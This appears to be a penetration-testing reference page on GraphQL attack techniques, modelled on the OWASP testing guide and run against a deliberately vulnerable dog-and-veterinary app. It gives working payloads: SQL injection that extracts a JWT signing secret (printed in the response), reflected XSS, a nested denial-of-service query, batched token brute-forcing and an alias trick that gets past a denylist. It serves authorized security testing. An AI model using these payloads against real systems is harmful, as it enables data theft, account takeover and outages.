# GraphQL — Attack Techniques

> Reference for **[GraphQL](../SKILL.md)**. Authorized testing only — read the [rules of engagement](../../../../CLAUDE.md) and the [shared methodology](../../../../references/methodology.md) first.

### Injection

GraphQL is the implementation of the API layer of an application, and as such, it usually forwards the requests to a back-end API or the database directly. This allows you to utilize any underlying vulnerability such as SQL injection, command injection, or cross-site scripting. Using GraphQL just changes the entry point of the malicious payload.

You can refer to other scenarios within the OWASP testing guide to get some ideas.

GraphQL also has scalars, which are usually used for custom data types that do not have native data types, such as DateTime. These types of data do not have out-of-the-box validation, making them good candidates for testing.

#### SQL Injection

The example application is vulnerable by design in the query `dogs(namePrefix: String, limit: Int = 500): [Dog!]` since the parameter `namePrefix` is concatenated in the SQL query. Concatenating user input is a common malpractice of applications that can expose them to SQL injection.

The following query extracts information from the `CONFIG` table within the database:

```graphql
query sqli {
  dogs(namePrefix: "ab%' UNION ALL SELECT 50 AS ID, C.CFGVALUE AS NAME, NULL AS VETERINARY_ID FROM CONFIG C LIMIT ? -- ", limit: 1000) {
    id
    name
  }
}
```

The response to this query is:

```json
{
  "data": {
    "dogs": [
      {
        "id": 1,
        "name": "Abi"
      },
      {
        "id": 2,
        "name": "Abime"
      },
      {
        "id": 3,
        "name": "..."
      },
      {
        "id": 50,
        "name": "$Nf!S?(.}DtV2~:Txw6:?;D!M+Z34^"
      }
    ]
  }
}
```

The query contains the secret that signs JWTs in the example application, which is very sensitive information.

In order to know what to look for in any particular application, it will be helpful to collect information about how the application is built and how the database tables are organized. You can also use tools like `sqlmap` to look for injection paths and even automate the extraction of data from the database.

#### Cross-Site Scripting (XSS)

Cross-site scripting occurs when an attacker injects executable code that is subsequently run by the browser. Learn about tests for XSS in the [Cross Site Scripting](https://wstg.owasp.org/latest/15-Client-side/01-Cross_Site_Scripting/) section of the Client-side chapter. You may test for reflected XSS using a payload from [Reflected Cross Site Scripting](https://wstg.owasp.org/latest/15-Client-side/01.1-Reflected_Cross_Site_Scripting/).

In this example, errors might reflect the input and could cause XSS to occur.

Payload:

```graphql
query xss  {
  myInfo(veterinaryId:"<script>alert('1')</script>" ,accessToken:"<script>alert('1')</script>") {
    id
    name
  }
}
```

Response:

```json
{
  "data": null,
  "errors": [
    {
      "message": "Validation error of type WrongType: argument 'veterinaryId' with value 'StringValue{value='<script>alert('1')</script>'}' is not a valid 'Int' @ 'myInfo'",
      "locations": [
        {
          "line": 2,
          "column": 10,
          "sourceName": null
        }
      ],
      "description": "argument 'veterinaryId' with value 'StringValue{value='<script>alert('1')</script>'}' is not a valid 'Int'",
      "validationErrorType": "WrongType",
      "queryPath": [
        "myInfo"
      ],
      "errorType": "ValidationError",
      "extensions": null,
      "path": null
    }
  ]
}
```

### Denial of Service (DoS) Queries

GraphQL exposes a very simple interface to allow developers to use nested queries and nested objects. This ability can also be used in a malicious way, by calling a deep nested query similar to a recursive function and causing a denial of service by using up CPU, memory, or other compute resources.

Looking back at *Figure 16.8-1*, you can see that it is possible to create a loop where a Dog object contains a Veterinary object. There could be an endless amount of nested objects.

This allows for a deep query which has the potential to overload the application:

```graphql
query dos {
  allDogs(onlyFree: false, limit: 1000000) {
    id
    name
    veterinary {
      id
      name
      dogs {
        id
        name
        veterinary {
          id
          name
          dogs {
            id
            name
            veterinary {
              id
              name
              dogs {
                id
                name
                veterinary {
                  id
                  name
                  dogs {
                    id
                    name
                    veterinary {
                      id
                      name
                      dogs {
                        id
                        name
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}
```

[GraphQL Cop](https://github.com/dolevf/graphql-cop) checks for several resource-abuse issues at once, including alias overloading, field duplication, directive overloading, array-based batching, and circular queries through introspection. The ZAP GraphQL add-on and InQL flag circular type references, such as the Dog and Veterinary loop above, when they import the schema.

There are multiple security measures that can be implemented to prevent these types of queries, listed in the [Remediation](#remediation) section. Abusive queries can cause issues like DoS for GraphQL deployments and should be included in testing.

### Batching Attacks

GraphQL supports batching of multiple queries into a single request. This allows users to request multiple objects or multiple instances of objects efficiently. However, an attacker can utilize this functionality in order to perform a batching attack. Sending more than a single query in one request looks like the following:

```graphql
[
  {
    query: < query 0 >,
    variables: < variables for query 0 >,
  },
  {
    query: < query 1 >,
    variables: < variables for query 1 >,
  },
  {
    query: < query n >
    variables: < variables for query n >,
  }
]
```

In the example application, a single request can be sent in order to extract all of the veterinary names using the guessable ID (it's an increasing integer). An attacker can then utilize the names in order to get access tokens. Instead of doing so in many requests, which might be blocked by a network security measure like a web application firewall or a rate limiter like Nginx, these requests may be batched. This means there would only be a couple of requests, which may allow for efficient brute forcing without being detected. Here is an example query:

```graphql
query {
  Veterinary(id: "1") {
    name
  }
  second:Veterinary(id: "2") {
    name
  }
  third:Veterinary(id: "3") {
    name
  }
}
```

This will provide the attacker with the names of the veterinaries and, as shown before, the names can be used to batch multiple queries requesting the auth tokens of those veterinaries. For example:

```graphql
query {
  auth(veterinaryName: "Julien")
  second: auth(veterinaryName:"Benoit")
}
```

Batching attacks can be used to bypass many security measures enforced on sites. It can also be used to enumerate objects and attempt to brute force multi-factor authentication or other sensitive information.

[CrackQL](https://github.com/nicholasaleks/CrackQL) automates this kind of attack: it takes a query and a CSV file of inputs and packs them into aliased batches, for example to spray passwords against a login mutation. InQL's batch attack feature does the same from inside Burp.

### Query Denylist Bypass via Aliases

GraphQL allows you to give any field in a query an alias - an alternative name used to label the result. This is a standard language feature, but it can be abused to evade poorly implemented security controls that look for specific field names.

Some deployments implement a query denylist using naive string or regular-expression matching on the raw GraphQL document (for example, rejecting any query that contains the field name `adminUsers` only when it appears as `adminUsers {` or `adminUsers(`, without fully parsing the syntax or building an AST). A robust implementation that searches for `adminUsers` as a substring anywhere in the request, or that correctly parses the query structure, will still detect aliased calls, because the underlying field name `adminUsers` remains present in the operation and is not renamed or removed by the alias. However, simplistic checks that do not handle the `aliasName: fieldName` syntax can be bypassed by issuing the same field under an alias, while the `adminUsers` resolver continues to execute on the server. In GraphQL terminology, `adminUsers` in the examples below is a field name; an operation name would appear after the `query` keyword (for example, `query GetAdmins { ... }`).

First, send the query directly to confirm it is blocked:

```graphql
query {
  adminUsers {
    id
    name
    email
  }
}
```

Response (blocked by denylist):

```json
{
  "errors": [
    {
      "message": "400 Bad Request: query not allowed"
    }
  ]
}
```

Then, resend the same query using an alias:

```graphql
query {
  s: adminUsers {
    id
    name
    email
  }
}
```

Response (denylist bypassed, data returned):

```json
{
  "data": {
    "s": [
      { "id": 1, "name": "Admin", "email": "admin@example.com" }
    ]
  }
}
```

The server resolves `s` as `adminUsers` because aliases are a GraphQL-layer construct - the underlying resolver runs normally. A denylist that matches only on the literal field name in the request body will not catch aliased calls.

For every query that appears to be blocked or restricted, try prefixing it with an arbitrary alias (e.g., `x:`, `s:`, `bypass:`) and observe whether the response changes from an error to a successful data payload.
